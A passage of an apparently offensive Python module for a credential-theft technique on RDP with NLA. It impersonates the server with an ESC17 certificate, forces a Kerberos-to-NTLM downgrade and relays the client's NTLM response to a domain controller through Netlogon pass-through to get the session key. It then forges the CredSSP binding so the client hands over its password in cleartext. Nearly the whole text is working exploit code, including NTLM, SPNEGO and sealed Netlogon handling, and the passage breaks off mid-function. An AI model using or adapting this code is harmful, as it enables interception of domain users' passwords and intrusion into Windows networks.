# -*- coding: utf-8 -*-
"""Technique T1 - CredSSP (NLA) termination via ESC17 cert + Netlogon pass-through.

Context: on an RDP with NLA enforced, we can neither downgrade (the client refuses)
nor blindly relay (the CredSSP `pubKeyAuth` binds the server public key not to the
TLS private key, but to the **NTLM session key**, cf. [MS-CSSP] 3.1.5).

T1 idea: adecrypt **terminates CredSSP by impersonating the legitimate server**.
We own a trusted ESC17 cert + its private key (so we terminate the TLS), BUT we lack
the NTLM session key to forge the `pubKeyAuth`. We obtain it from the DC via
**Netlogon pass-through** with a machine account we control: the DC validates the
client NTLMv2 response (computed with OUR serverChallenge) and returns the
`SessionBaseKey` (= UserSessionKey). We then derive the session key, answer with a
valid `pubKeyAuth`, and the client delegates its password to us **in cleartext**
(`TSPasswordCreds`), even with NLA enforced on both sides.

IMPORTANT: CredSSP on Windows encapsulates NTLM inside **SPNEGO** (the negoTokens are
NOT raw NTLM). The 1st negoToken is a SPNEGO negTokenInit carrying the mechTypes list
+ a mechToken = NTLM Type1; the following ones are negTokenResp. We therefore must
unwrap/rewrap SPNEGO (impacket.spnego) and handle the mechListMIC.

CredSSP server flow (server role):
  1. X.224: we ACCEPT HYBRID (Connection Confirm PROTOCOL_HYBRID) -> the client does CredSSP.
  2. TLS: we wrap the client socket with the ESC17 cert (context provided by the rdp mode).
  3. TSRequest #1 (C->S): negoToken = SPNEGO negTokenInit{ mechTypes, optimistic mechToken }.
     On Windows, mechTypes = [Kerberos, Kerberos, NEGOEX, NTLM] and the mechToken is a
     Kerberos AP-REQ (preferred mech). We DOWNGRADE to NTLM:
     3a. (S->C) negTokenResp{ accept-incomplete, supportedMech=NTLM } WITHOUT responseToken
         -> NTLM selection, we solicit the Type1.
     3b. (C->S) negTokenResp{ responseToken=NTLM Type1 }.
     (If the optimistic mechToken was already NTLM, we skip 3a/3b.)
  4. TSRequest    (S->C): negTokenResp{ accept-incomplete, responseToken=NTLM Type2 },
                            serverChallenge chosen by us.
  5. TSRequest    (C->S): negTokenResp{ responseToken=NTLM Type3 [, mechListMIC] }
                            + pubKeyAuth + clientNonce.  (mechListMIC MANDATORY if downgrade.)
  6. Netlogon pass-through: we relay (serverChallenge, NtChallengeResponse) to the DC ->
     SessionBaseKey.
  7. NTLM session key derivation ([MS-NLMP]) -> sealing keys.
  8. TSRequest    (S->C): [negTokenResp accept-completed + our mechListMIC if the client
     sent one] + pubKeyAuth = GSS_WrapEx(SHA256("...Server-To-Client..."+nonce+pubkey)).
  9. TSRequest #3 (C->S): authInfo = GSS_WrapEx(TSCredentials) -> cleartext password.

CAUTION (points to validate in the lab, cf. report): mechListMIC encoding/verification
(seqnum and RC4 stream vs pubKeyAuth), exact PublicKey format for the binding hash
(PKCS#1 vs SubjectPublicKeyInfo) and RC4 sequence number handling (continuous client
stream). The Netlogon channel is SEALED (RPC sign+seal, required by CVE-2020-1472/RequireSeal
on modern DCs): the returned UserSessionKey is already in cleartext (the RPC SSP unseals the
stub) and serves directly as SessionBaseKey, no extra application-level decryption.
"""
import hashlib
import hmac
import os
import struct
import time

from ..logging_utils import cred, log
# reuse the minimal BER/DER helpers from the ldaps mode (no duplication)
from .ldaps import _ber_int, _len_enc, _read_tlv, _tlv

# --------------------------------------------------------------------------- #
# NTLM ([MS-NLMP]) and CredSSP ([MS-CSSP]) constants
# --------------------------------------------------------------------------- #
NTLMSSP_NEGOTIATE_UNICODE = 0x00000001
NTLMSSP_REQUEST_TARGET = 0x00000004
NTLMSSP_NEGOTIATE_SIGN = 0x00000010
NTLMSSP_NEGOTIATE_SEAL = 0x00000020
NTLMSSP_NEGOTIATE_NTLM = 0x00000200
NTLMSSP_TARGET_TYPE_DOMAIN = 0x00010000
NTLMSSP_NEGOTIATE_EXTENDED_SESSIONSECURITY = 0x00080000
NTLMSSP_NEGOTIATE_TARGET_INFO = 0x00800000
NTLMSSP_NEGOTIATE_VERSION = 0x02000000
NTLMSSP_NEGOTIATE_128 = 0x20000000
NTLMSSP_NEGOTIATE_KEY_EXCH = 0x40000000
NTLMSSP_NEGOTIATE_56 = 0x80000000

# AV_PAIR ids (TargetInfo)
AV_EOL = 0x0000
AV_NB_COMPUTER = 0x0001
AV_NB_DOMAIN = 0x0002
AV_DNS_COMPUTER = 0x0003
AV_DNS_DOMAIN = 0x0004
AV_TIMESTAMP = 0x0007

# CVE-2018-0886 binding strings (null-terminated, cf. [MS-CSSP] 3.1.5)
CLIENT_TO_SERVER = b"CredSSP Client-To-Server Binding Hash\x00"
SERVER_TO_CLIENT = b"CredSSP Server-To-Client Binding Hash\x00"

TSREQUEST_VERSION = 6            # advertised CredSSP version (>=5 -> patched binding hash)

# SPNEGO OID of the NTLM mechanism (1.3.6.1.4.1.311.2.2.10) - DER value (without the OID tag)
NTLM_OID = b"+\x06\x01\x04\x01\x827\x02\x02\n"
# Kerberos OID (to detect a Kerberos-only negTokenInit -> T1 not applicable)
KRB5_OIDS = (b"*\x86H\x82\xf7\x12\x01\x02\x02",       # MS KRB5
             b"*\x86H\x86\xf7\x12\x01\x02\x02")       # KRB5


# --------------------------------------------------------------------------- #
# Extraction of the ESC17 cert public key (for pubKeyAuth)
# --------------------------------------------------------------------------- #
def server_public_key(cert_pem):
    """PublicKey expected by [MS-CSSP]: the raw RSA key (DER PKCS#1 = RSAPublicKey),
    i.e. the CONTENT of the subjectPublicKey BIT STRING (not the whole SubjectPublicKeyInfo).

    This is what i2d_PublicKey() returns historically on the OpenSSL/FreeRDP side.
    UNCERTAIN (lab): some stacks expect the full SubjectPublicKeyInfo ->
    see _spki_public_key() as fallback.
    """
    from cryptography import x509
    from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat
    cert = x509.load_pem_x509_certificate(cert_pem)
    return cert.public_key().public_bytes(Encoding.DER, PublicFormat.PKCS1)


def spki_public_key(cert_pem):
    """Fallback: full SubjectPublicKeyInfo (to test if the PKCS#1 binding fails)."""
    from cryptography import x509
    from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat
    cert = x509.load_pem_x509_certificate(cert_pem)
    return cert.public_key().public_bytes(Encoding.DER,
                                          PublicFormat.SubjectPublicKeyInfo)


# --------------------------------------------------------------------------- #
# TSRequest ([MS-CSSP]) - DER encoding / decoding
# --------------------------------------------------------------------------- #
def _ts_request(version=TSREQUEST_VERSION, nego_token=None, auth_info=None,
                pub_key_auth=None, error_code=None, client_nonce=None):
    """Encodes a TSRequest. negoTokens carries a single NegoData (sufficient here)."""
    body = _tlv(0xA0, _ber_int(version))                      # [0] version
    if nego_token is not None:
        nego_data = _tlv(0x30, _tlv(0xA0, _tlv(0x04, nego_token)))  # NegoData{ [0] token }
        body += _tlv(0xA1, _tlv(0x30, nego_data))            # [1] SEQUENCE OF NegoData
    if auth_info is not None:
        body += _tlv(0xA2, _tlv(0x04, auth_info))            # [2] authInfo
    if pub_key_auth is not None:
        body += _tlv(0xA3, _tlv(0x04, pub_key_auth))         # [3] pubKeyAuth
    if error_code is not None:
        body += _tlv(0xA4, _ber_int(error_code))             # [4] errorCode
    if client_nonce is not None:
        body += _tlv(0xA5, _tlv(0x04, client_nonce))         # [5] clientNonce
    return _tlv(0x30, body)


def _parse_ts_request(data):
    """Decodes a TSRequest -> dict {version, nego_tokens[list], auth_info, pub_key_auth,
    error_code, client_nonce}."""
    out = {"nego_tokens": [], "auth_info": None, "pub_key_auth": None,
           "error_code": None, "client_nonce": None, "version": None}
    _, body, _ = _read_tlv(data, 0)                           # outer SEQUENCE
    i = 0
    while i < len(body):
        tag, val, i = _read_tlv(body, i)
        if tag == 0xA0:                                      # [0] version
            _, v, _ = _read_tlv(val, 0)
            out["version"] = int.from_bytes(v, "big")
        elif tag == 0xA1:                                    # [1] negoTokens
            _, seqof, _ = _read_tlv(val, 0)                  # SEQUENCE OF
            j = 0
            while j < len(seqof):
                _, negodata, j = _read_tlv(seqof, j)         # NegoData SEQUENCE
                _, a0, _ = _read_tlv(negodata, 0)            # [0]
                _, token, _ = _read_tlv(a0, 0)               # OCTET STRING
                out["nego_tokens"].append(token)
        elif tag == 0xA2:                                    # [2] authInfo
            _, v, _ = _read_tlv(val, 0)
            out["auth_info"] = v
        elif tag == 0xA3:                                    # [3] pubKeyAuth
            _, v, _ = _read_tlv(val, 0)
            out["pub_key_auth"] = v
        elif tag == 0xA4:                                    # [4] errorCode
            out["error_code"] = int.from_bytes(val, "big")
        elif tag == 0xA5:                                    # [5] clientNonce
            _, v, _ = _read_tlv(val, 0)
            out["client_nonce"] = v
    return out


# TSCredentials / TSPasswordCreds ([MS-CSSP])
def _parse_ts_credentials(data):
    """TSCredentials{ [0] credType, [1] credentials } -> (domain, user, password) or None."""
    _, body, _ = _read_tlv(data, 0)
    i = 0
    cred_type = None
    creds = None
    while i < len(body):
        tag, val, i = _read_tlv(body, i)
        if tag == 0xA0:
            _, v, _ = _read_tlv(val, 0)
            cred_type = int.from_bytes(v, "big")
        elif tag == 0xA1:
            _, v, _ = _read_tlv(val, 0)                      # OCTET STRING = TSPasswordCreds
            creds = v
    if cred_type != 1 or creds is None:                     # 1 = TSPasswordCreds
        log.warning("[T1] TSCredentials credType=%s not handled (expected 1)", cred_type)
        return None
    _, pc, _ = _read_tlv(creds, 0)                          # TSPasswordCreds SEQUENCE
    fields = []
    j = 0
    while j < len(pc) and len(fields) < 3:
        _, val, j = _read_tlv(pc, j)                        # [0]/[1]/[2] OCTET STRING
        _, s, _ = _read_tlv(val, 0)
        fields.append(s.decode("utf-16-le", "replace"))
    if len(fields) < 3:
        return None
    return fields[0], fields[1], fields[2]                  # domain, user, password


# --------------------------------------------------------------------------- #
# SPNEGO ([RFC 4178]): unwrapping / rewrapping around NTLM
# (impacket.spnego: SPNEGO_NegTokenInit / SPNEGO_NegTokenResp)
# --------------------------------------------------------------------------- #
def is_spnego(token):
    """True if the negoToken is SPNEGO (0x60 GSSAPI / 0xA0 negTokenInit /
    0xA1 negTokenResp), False if it is raw NTLM ('NTLMSSP\\x00')."""
    if not token:
        return False
    if token.startswith(b"NTLMSSP\x00"):
        return False
    return token[0] in (0x60, 0xA0, 0xA1)


def _mech_types_der(mech_oids):
    """Re-encodes the exact MechTypeList (SEQUENCE OF OID) as signed by the
    mechListMIC. mech_oids = list of OID values (DER, without the 0x06 tag)."""
    inner = b""
    for oid in mech_oids:
        inner += _tlv(0x06, oid)
    return _tlv(0x30, inner)                                # SEQUENCE OF MechType


def parse_nego_init(token):
    """negTokenInit -> (ntlm_type1|None, mech_oids[list], mechlist_der).

    mechlist_der = the exact DER encoding of the SEQUENCE OF OID (for the mechListMIC)."""
    from impacket.spnego import SPNEGO_NegTokenInit
    n = SPNEGO_NegTokenInit(token)
    mech_oids = list(n["MechTypes"])
    mech_token = n.fields.get("MechToken")
    return mech_token, mech_oids, _mech_types_der(mech_oids)


def build_nego_resp_select():
    """SELECTION server negTokenResp (Kerberos->NTLM downgrade): negState=request-mic
    + supportedMech=NTLM, WITHOUT responseToken. Forces the client to restart on NTLM.

    negState=request-mic (0x03) and NOT accept-incomplete (0x01): this is the RFC 4178
    section 4.2.2 signal that tells the client the selected mech (NTLM) differs from its
    preferred mech (Kerberos) and that a mechListMIC exchange will be required. A real
    Windows server replies with exactly this (cf. smbserver.py: a1153013 30030a0103
    a10c060a<NTLM OID>). With accept-incomplete, the downgrade client does not expect the
    MIC protocol and REJECTS (falls back to SSL-only)."""
    from impacket.spnego import SPNEGO_NegTokenResp
    r = SPNEGO_NegTokenResp()
    r["NegState"] = b"\x03"                                 # request-mic (non-preferred downgrade)
    r["SupportedMech"] = NTLM_OID
    return r.getData()


def build_nego_resp_challenge(ntlm_type2, with_supported_mech=True):
    """Server negTokenResp carrying the Type2: accept-incomplete + responseToken=Type2.
    supportedMech is only required in the server's 1st reply; after an explicit selection
    (downgrade), it can be omitted (with_supported_mech=False)."""
    # CAUTION: impacket SPNEGO_NegTokenResp.getData() DROPS the responseToken when
    # supportedMech is absent (no negState+responseToken branch -> it only emits the
    # negState). On the downgrade path, supportedMech is already selected and must be
    # omitted, so we encode the negTokenResp by hand.
    inner = _tlv(0xA0, _tlv(0x0A, b"\x01"))                 # [0] negState = accept-incomplete
    if with_supported_mech:
        inner += _tlv(0xA1, _tlv(0x06, NTLM_OID))          # [1] supportedMech = NTLM OID
    inner += _tlv(0xA2, _tlv(0x04, ntlm_type2))            # [2] responseToken = NTLM Type2
    return _tlv(0xA1, _tlv(0x30, inner))                    # negTokenResp


def build_nego_resp_final(mechlist_mic=None):
    """Server negTokenResp (last reply, accompanies the pubKeyAuth):
    accept-completed [+ mechListMIC]. No responseToken."""
    from impacket.spnego import ASN1_ENUMERATED, ASN1_MECH_LIST_MIC, ASN1_OCTET_STRING, \
        ASN1_SEQUENCE, asn1encode
    body = struct.pack("B", 0xA0) + asn1encode(              # negState [0]
        struct.pack("B", ASN1_ENUMERATED) + asn1encode(b"\x00"))   # accept-completed
    if mechlist_mic is not None:
        body += struct.pack("B", ASN1_MECH_LIST_MIC) + asn1encode(  # mechListMIC [3]
            struct.pack("B", ASN1_OCTET_STRING) + asn1encode(mechlist_mic))
    return struct.pack("B", 0xA1) + asn1encode(
        struct.pack("B", ASN1_SEQUENCE) + asn1encode(body))


def parse_nego_resp(token):
    """Client negTokenResp -> (response_token|None, mechlist_mic|None, neg_state|None).

    impacket extracts neither the mechListMIC ([3]) nor reliably the negState when there
    is only a responseToken: we recover them by hand. neg_state: 0=accept-completed,
    1=accept-incomplete, 2=reject, 3=request-mic, None=absent."""
    from impacket.spnego import SPNEGO_NegTokenResp
    response_token = None
    try:
        response_token = SPNEGO_NegTokenResp(token).fields.get("ResponseToken")
    except Exception:
        pass                                               # some resp only have negState
    mechlist_mic = _extract_mechlist_mic(token)
    neg_state = _extract_neg_state(token)
    return response_token, mechlist_mic, neg_state


def _extract_neg_state(token):
    """Extracts negState [0] ENUMERATED from a negTokenResp (manual DER parse)."""
    try:
        if not token or token[0] != 0xA1:
            return None
        _, inner, _ = _read_tlv(token, 0)                  # content of [0xA1]
        _, seq, _ = _read_tlv(inner, 0)                    # SEQUENCE
        tag, val, _ = _read_tlv(seq, 0)
        if tag == 0xA0:                                    # negState [0]
            _, enum, _ = _read_tlv(val, 0)                 # ENUMERATED
            return enum[0] if enum else None
    except Exception:
        return None
    return None


def _extract_mechlist_mic(token):
    """Extracts the mechListMIC [3] OCTET STRING from a negTokenResp (manual DER parse).
    Structure: 0xA1 { SEQUENCE { [0]negState [1]suppMech [2]respToken [3]mechListMIC } }."""
    try:
        if not token or token[0] != 0xA1:
            return None
        _, inner, _ = _read_tlv(token, 0)                  # content of [0xA1]
        _, seq, _ = _read_tlv(inner, 0)                    # SEQUENCE
        i = 0
        while i < len(seq):
            tag, val, i = _read_tlv(seq, i)
            if tag == 0xA3:                                # mechListMIC [3]
                _, mic, _ = _read_tlv(val, 0)              # OCTET STRING
                return mic
    except Exception:
        return None
    return None


# --------------------------------------------------------------------------- #
# NTLM: Type2 (CHALLENGE), sealing/unsealing, key derivation
# --------------------------------------------------------------------------- #
def _av_pair(av_id, value):
    return struct.pack("<HH", av_id, len(value)) + value


def _now_filetime():
    return int((time.time() + 11644473600) * 10_000_000)


def build_type2(server_challenge, domain, computer, dns_domain=None, dns_computer=None):
    """Builds a raw NTLM CHALLENGE (Type2) message.

    server_challenge: 8 bytes chosen by us (to remember for Netlogon).
    Flags consistent with a modern NLA server (KEY_EXCH + EXTENDED_SESSIONSECURITY).
    """
    dns_domain = dns_domain or domain
    dns_computer = dns_computer or computer
    flags = (NTLMSSP_NEGOTIATE_UNICODE | NTLMSSP_REQUEST_TARGET
             | NTLMSSP_NEGOTIATE_SIGN | NTLMSSP_NEGOTIATE_SEAL
             | NTLMSSP_NEGOTIATE_NTLM | NTLMSSP_TARGET_TYPE_DOMAIN
             | NTLMSSP_NEGOTIATE_EXTENDED_SESSIONSECURITY
             | NTLMSSP_NEGOTIATE_TARGET_INFO | NTLMSSP_NEGOTIATE_VERSION
             | NTLMSSP_NEGOTIATE_128 | NTLMSSP_NEGOTIATE_KEY_EXCH
             | NTLMSSP_NEGOTIATE_56)

    target_name = domain.encode("utf-16-le")
    target_info = (
        _av_pair(AV_NB_DOMAIN, domain.encode("utf-16-le"))
        + _av_pair(AV_NB_COMPUTER, computer.encode("utf-16-le"))
        + _av_pair(AV_DNS_DOMAIN, dns_domain.encode("utf-16-le"))
        + _av_pair(AV_DNS_COMPUTER, dns_computer.encode("utf-16-le"))
        + _av_pair(AV_TIMESTAMP, struct.pack("<Q", _now_filetime()))
        + _av_pair(AV_EOL, b"")
    )

    # offsets: fixed header then TargetName then TargetInfo. With NEGOTIATE_VERSION,
    # the Version field (8 bytes) follows TargetInfoFields, so the payload starts at 56
    # (not 48): Sig8 + Type4 + TargetNameFields8 + Flags4 + Challenge8 + Reserved8 +
    # TargetInfoFields8 + Version8 = 56. A wrong offset makes the Type2 unreadable.
    hdr_len = 56
    tn_off = hdr_len
    ti_off = tn_off + len(target_name)
    version = b"\x0a\x00\x00\x00\x00\x00\x00\x0f"          # Windows 10, NTLM rev 15

    msg = b"NTLMSSP\x00"
    msg += struct.pack("<I", 2)                             # MessageType = CHALLENGE
    msg += struct.pack("<HHI", len(target_name), len(target_name), tn_off)
    msg += struct.pack("<I", flags)
    msg += server_challenge                                 # 8 bytes
    msg += b"\x00" * 8                                      # Reserved
    msg += struct.pack("<HHI", len(target_info), len(target_info), ti_off)
    msg += version
    msg += target_name
    msg += target_info
    return msg, flags


def parse_type3(type3):
    """Parses the NTLM AUTHENTICATE (Type3) via impacket -> dict of the useful fields."""
    from impacket.ntlm import NTLMAuthChallengeResponse
    r = NTLMAuthChallengeResponse()
    r.fromString(type3)
    dom = r["domain_name"].decode("utf-16-le", "replace")
    usr = r["user_name"].decode("utf-16-le", "replace")
    wks = r["host_name"].decode("utf-16-le", "replace")
    return {
        "domain": dom,
        "user": usr,
        "workstation": wks,
        "lm_response": bytes(r["lanman"]),
        "nt_response": bytes(r["ntlm"]),
        "enc_random_session_key": bytes(r["session_key"]),
        "flags": r["flags"],
    }


def derive_session_key(session_base_key, enc_random_session_key, flags):
    """[MS-NLMP]: NTLMv2 -> KeyExchangeKey = SessionBaseKey. Then, if KEY_EXCH,
    ExportedSessionKey = RC4K(KeyExchangeKey, EncryptedRandomSessionKey)."""
    from Cryptodome.Cipher import ARC4
    key_exchange_key = session_base_key                      # NTLMv2 + ext. session security
    if flags & NTLMSSP_NEGOTIATE_KEY_EXCH:
        if len(enc_random_session_key) != 16:
            log.warning("[T1] EncryptedRandomSessionKey length=%d (expected 16)",
                        len(enc_random_session_key))
        exported = ARC4.new(key_exchange_key).decrypt(enc_random_session_key)  # RC4K
    else:
        exported = key_exchange_key
    return exported


def _make_keys(exported_session_key, flags):
    """Derives the client & server signing/sealing keys + RC4 handles."""
    from Cryptodome.Cipher import ARC4
    from impacket.ntlm import SEALKEY, SIGNKEY
    keys = {
        "client_sign": SIGNKEY(flags, exported_session_key, "Client"),
        "client_seal": SEALKEY(flags, exported_session_key, "Client"),
        "server_sign": SIGNKEY(flags, exported_session_key, "Server"),
        "server_seal": SEALKEY(flags, exported_session_key, "Server"),
    }
    # stateful RC4 handles (one per direction). Since RC4 is symmetric, .encrypt serves
    # both to seal and to unseal as long as the stream stays continuous and aligned.
    keys["client_handle"] = ARC4.new(keys["client_seal"]).encrypt
    keys["server_handle"] = ARC4.new(keys["server_seal"]).encrypt
    return keys


def _mac_checksum(signing_key, seq, message):
    return hmac.new(signing_key, struct.pack("<i", seq) + message, hashlib.md5).digest()[:8]


def gss_wrap(flags, signing_key, seal_handle, message, seq):
    """GSS_WrapEx (NTLM, ext. session security): returns signature(16) + sealed data.
    RC4 stream order = data THEN checksum (cf. [MS-NLMP] 3.4.3 SEAL)."""
    sealed = seal_handle(message)                            # RC4(message)
    checksum = _mac_checksum(signing_key, seq, message)
    if flags & NTLMSSP_NEGOTIATE_KEY_EXCH:
        checksum = seal_handle(checksum)                     # RC4(checksum) AFTER the message
    signature = struct.pack("<I", 1) + checksum + struct.pack("<I", seq)  # ver+chk(8)+seq
    return signature + sealed


def gss_unwrap(flags, signing_key, seal_handle, wire, seq):
    """Inverse of gss_wrap: (plaintext, mac_ok). Consumes the RC4 stream in the SAME
    order as the sender (message then checksum) -> preserves the alignment for the
    next message on the same direction (client pubKeyAuth seq0 -> authInfo seq1)."""
    signature, sealed = wire[:16], wire[16:]
    plaintext = seal_handle(sealed)                          # RC4(sealed) = plaintext
    recv_checksum = signature[4:12]
    calc = _mac_checksum(signing_key, seq, plaintext)
    if flags & NTLMSSP_NEGOTIATE_KEY_EXCH:
        recv_checksum = seal_handle(recv_checksum)           # advance the stream by 8 bytes
    mac_ok = hmac.compare_digest(recv_checksum, calc)
    return plaintext, mac_ok


def gss_unwrap_derive_seq(flags, signing_key, seal_handle, wire, seq_candidates):
    """Like gss_unwrap but DERIVES the seqnum: unseals ONCE (the RC4 keystream is
    stateful, we cannot replay), then searches among `seq_candidates` for the seq s such that
    HMAC(signing_key, s, plaintext)[:8] == the decrypted received checksum. Returns
    (plaintext, winning_seq|None, mac_ok). Consumes the seal_handle only once."""
    signature, sealed = wire[:16], wire[16:]
    plaintext = seal_handle(sealed)                          # RC4(sealed) = plaintext (only once)
    recv_checksum = signature[4:12]
    if flags & NTLMSSP_NEGOTIATE_KEY_EXCH:
        recv_checksum = seal_handle(recv_checksum)           # advance the stream by 8 bytes (only once)
    for s in seq_candidates:
        if hmac.compare_digest(recv_checksum, _mac_checksum(signing_key, s, plaintext)):
            return plaintext, s, True
    return plaintext, None, False


def gss_get_mic(flags, signing_key, seal_handle, message, seq):
    """GSS_GetMIC (NTLM SIGN): 16-byte signature over `message` (SPNEGO mechListMIC).
    With NEGOTIATE_KEY_EXCH, the checksum is RC4-sealed (8 bytes consumed on the
    seal_handle), behavior confirmed in the lab (mechListMIC MAC_ok=True in both
    directions). The message itself is NOT sealed (SIGN, not SEAL)."""
    checksum = _mac_checksum(signing_key, seq, message)
    if flags & NTLMSSP_NEGOTIATE_KEY_EXCH:
        checksum = seal_handle(checksum)                     # RC4(checksum) -> 8 bytes
    return struct.pack("<I", 1) + checksum + struct.pack("<I", seq)


def gss_verify_mic(flags, signing_key, seal_handle, message, wire_mic, seq):
    """Verifies a received mechListMIC; consumes 8 bytes of the seal_handle (KEY_EXCH) like
    gss_get_mic, to stay symmetric with the sender side (lab: MAC_ok=True)."""
    recv_checksum = wire_mic[4:12]
    calc = _mac_checksum(signing_key, seq, message)
    if flags & NTLMSSP_NEGOTIATE_KEY_EXCH:
        recv_checksum = seal_handle(recv_checksum)           # advance the stream by 8 bytes
    return hmac.compare_digest(recv_checksum, calc)


# --------------------------------------------------------------------------- #
# Pass-through Netlogon ([MS-NRPC]) via impacket.dcerpc.v5.nrpc
# --------------------------------------------------------------------------- #
def _samlogon_ex_fallback(nrpc, rpc, computer, domain, username, workstation,
                          server_challenge, nt_response, lm_response):
    """Fallback: NetrLogonSamLogonEx (opnum 39, WITHOUT authenticator) on the ALREADY
    sealed channel. Useful if SamLogonWithFlags+authenticator stumbles on the credential chain."""
    request = _build_network_info(nrpc, computer, domain, username, workstation,
                                  server_challenge, nt_response, lm_response,
                                  with_auth=False)
    log.info("[T1][NRPC] NetrLogonSamLogonEx (sealed, fallback) -> %s\\%s", domain, username)
    resp = rpc.request(request)
    return resp["ValidationInformation"]["ValidationSam4"]


def _build_network_info(nrpc, computer, domain, username, workstation,
                        server_challenge, nt_response, lm_response, with_auth=True):
    """Fills a SamLogon(WithFlags/Ex) request in NETLOGON_NETWORK_TRANSITIVE_INFO
    (like smbserver). with_auth=True -> NetrLogonSamLogonWithFlags (Authenticator)."""
    request = (nrpc.NetrLogonSamLogonWithFlags() if with_auth
               else nrpc.NetrLogonSamLogonEx())
    request["LogonServer"] = "\x00"
    request["ComputerName"] = computer + "\x00"
    request["ValidationLevel"] = nrpc.NETLOGON_VALIDATION_INFO_CLASS.NetlogonValidationSamInfo4
    request["LogonLevel"] = nrpc.NETLOGON_LOGON_INFO_CLASS.NetlogonNetworkTransitiveInformation
    request["LogonInformation"]["tag"] = nrpc.NETLOGON_LOGON_INFO_CLASS.NetlogonNetworkTransitiveInformation
    net = request["LogonInformation"]["LogonNetworkTransitive"]
    net["Identity"]["LogonDomainName"] = domain
    # ParameterControl: bit K (2**11) required for an NTLM network logon (MS-APDS 3.1.5.2;
    # otherwise STATUS_NOLOGON_WORKSTATION_TRUST_ACCOUNT if the validating account is a machine).
    net["Identity"]["ParameterControl"] = 2 ** 11
    net["Identity"]["UserName"] = username
    net["Identity"]["Workstation"] = workstation or ""
    net["LmChallenge"] = server_challenge                    # OUR serverChallenge (8 bytes)
    net["NtChallengeResponse"] = nt_response                 # client NTLMv2
    net["LmChallengeResponse"] = lm_response or (b"\x00" * 24)
    request["ExtraFlags"] = 0
    return request


def netlogon_session_base_key(cfg, domain, username, workstation,
                              server_challenge, nt_response, lm_response,
                              enc_random_session_key, ntlm_flags):
    """Opens a SEALED Netlogon secure channel (RPC sign+seal, required by the
    CVE-2020-1472/RequireSeal hardening on modern DCs), performs a NetrLogonSamLogonWithFlags
    (NETLOGON_NETWORK_TRANSITIVE_INFO) with OUR serverChallenge as LmChallenge and the
    client NtChallengeResponse, and returns the client's NTLM ExportedSessionKey.

    EXACT replica of the proven pattern in smbserver.py::setupConnection/logonUserAndGet-
    SessionKey:
      1. connect + PLAIN bind (no auth set)
      2. hNetrServerReqChallenge -> serverChallenge; ComputeSessionKeyAES/CredentialAES
      3. hNetrServerAuthenticate3 (WorkstationSecureChannel)
      4. set_credentials(account,"ignored",domain); set_auth_type(NETLOGON);
         set_auth_level(PKT_PRIVACY)
      5. bind(..., alter=1)  <-- ALTER_CONTEXT: the re-bind that enables sealing ONCE
         the session key is known (without it, ReqChallenge/Auth3 would go out sealed with
         no key -> 'Bind context rejected: invalid_checksum').
      6. set_session_key(sessionKey); set_aes(True); hNetrLogonGetCapabilities (advances
         the authenticator chain, like smbserver)
      7. NetrLogonSamLogonWithFlags sealed + authenticator.

    The returned UserSessionKey is in cleartext (the RPC SSP unseals the stub). The NTLM
    ExportedSessionKey = generateEncryptedSessionKey(UserSessionKey, EncryptedRandomSessionKey)
    if KEY_EXCH, otherwise UserSessionKey directly (cf. smbserver).
    """
    from impacket.dcerpc.v5 import epm, nrpc, transport
    from impacket.dcerpc.v5 import rpcrt

    machine = cfg["machine_account"]                         # 'WK-ATT$' or 'WK-ATT'
    computer = machine[:-1] if machine.endswith("$") else machine   # NetBIOS WITHOUT $
    account = computer + "$"                                  # sAMAccountName: ALWAYS with $
    nthash = cfg["machine_nthash"]                           # 16 bytes
    dc_ip = cfg["dc_ip"]
    dc_name = cfg.get("dc_name") or dc_ip
    primary_name = "\\\\" + dc_name                          # PrimaryName = handle \\DC
    mach_domain = cfg["domain"]                              # domain of the machine account

    log.info("[T1][NRPC] binding Netlogon %s (machine account %s)", dc_ip, machine)
    binding = epm.hept_map(dc_ip, nrpc.MSRPC_UUID_NRPC, protocol="ncacn_ip_tcp")
    rpc = transport.DCERPCTransportFactory(binding).get_dce_rpc()

    # 1) PLAIN bind (no auth): ReqChallenge/Auth3 must go out IN CLEARTEXT.
    rpc.connect()
    rpc.bind(nrpc.MSRPC_UUID_NRPC)

    # 2) mutual challenge + Netlogon session key (AES)
    client_challenge = os.urandom(8)
    resp = nrpc.hNetrServerReqChallenge(rpc, primary_name, computer + "\x00", client_challenge)
    dc_challenge = resp["ServerChallenge"]
    session_key = nrpc.ComputeSessionKeyAES(None, client_challenge, dc_challenge, nthash)
    client_cred = nrpc.ComputeNetlogonCredentialAES(client_challenge, session_key)

    # 3) secure channel authentication
    neg_flags = 0x212FFFFF                                   # includes NETLOGON_NEG_SUPPORTS_AES
    nrpc.hNetrServerAuthenticate3(
        rpc, primary_name + "\x00", account + "\x00",
        nrpc.NETLOGON_SECURE_CHANNEL_TYPE.WorkstationSecureChannel,
        computer + "\x00", client_cred, neg_flags)

    # 4-5) set the auth THEN re-bind ALTER_CONTEXT (enables sealing with the session key)
    rpc.set_credentials(account, "THIS_IS_IGNORED_IN_IMPACKET", mach_domain)
    rpc.set_auth_type(rpcrt.RPC_C_AUTHN_NETLOGON)
    rpc.set_auth_level(rpcrt.RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
    rpc.bind(nrpc.MSRPC_UUID_NRPC, alter=1)

    # 6) session key + AES on the sealed channel, then GetCapabilities (advances the authenticator)
    rpc.set_session_key(session_key)
    try:
        rpc.set_aes(True)                                    # nrpc.SEAL in AES-CFB8
    except AttributeError:
        pass                                                 # old impacket without set_aes
    auth = nrpc.ComputeNetlogonAuthenticatorAES(client_cred, session_key)
    caps = nrpc.hNetrLogonGetCapabilities(rpc, primary_name, computer, auth)
    ret_auth = caps["ReturnAuthenticator"]
    log.info("[T1][NRPC] alter bind (ALTER_CONTEXT) OK, AES-sealed channel, "
             "GetCapabilities OK (authenticator primed)")

    # 7) NetrLogonSamLogonWithFlags SEALED + authenticator (smbserver pattern)
    validation = None
    try:
        request = _build_network_info(nrpc, computer, domain, username, workstation,
                                      server_challenge, nt_response, lm_response,
                                      with_auth=True)
        request["Authenticator"] = nrpc.ComputeNetlogonAuthenticatorAES(client_cred, session_key)
        request["ReturnAuthenticator"]["Credential"] = b"\x00" * 8
        request["ReturnAuthenticator"]["Timestamp"] = 0
        log.info("[T1][NRPC] NetrLogonSamLogonWithFlags (sealed+auth) -> %s\\%s (wks=%s)",
                 domain, username, workstation)
        resp = rpc.request(request)
        validation = resp["ValidationInformation"]["ValidationSam4"]
        log.info("[T1][NRPC] validation received (SamLogonWithFlags sealed)")
    except Exception as e:
